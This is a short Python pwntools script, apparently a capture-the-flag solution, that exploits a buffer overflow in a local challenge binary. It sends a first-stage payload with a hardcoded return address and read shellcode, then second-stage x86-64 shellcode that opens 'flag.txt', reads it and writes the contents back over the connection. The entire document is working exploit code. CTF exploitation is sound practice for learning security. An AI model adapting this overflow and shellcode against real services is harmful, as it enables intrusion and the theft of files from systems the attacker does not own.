#!/usr/bin/python3
from pwn import * 

exe = ELF('chall', checksec=False)
#p = process(exe.path)
p = remote('127.0.0.1',7008)
#gdb.attach(p)

sc = asm(
'''
xor rdi,rdi
mov rdx,0x200
mov rsi,rcx
syscall
''',arch='amd64')

pl = b'a'*8
pl += sc.ljust(16,b'\0')
pl += p64(0x0000000000401236)

p.sendline(pl)

shellcode = asm(
f'''
mov rax,0x101
mov rdi, -100
mov rdx, 0
mov r10,0
syscall

mov rdi, rax
add rcx,0x438
mov rsi, rcx
mov rdx, 0x50
mov rax, 0
syscall

mov rdi,1
push 0x50
push rsi
mov rsi, rsp  
mov rdx, 1 
mov rax, 0x14
syscall   
''',arch='amd64')



payload = b'flag.txt' + b'\0'*7 + shellcode
sleep(0.5)
p.send(payload)

 



p.interactive()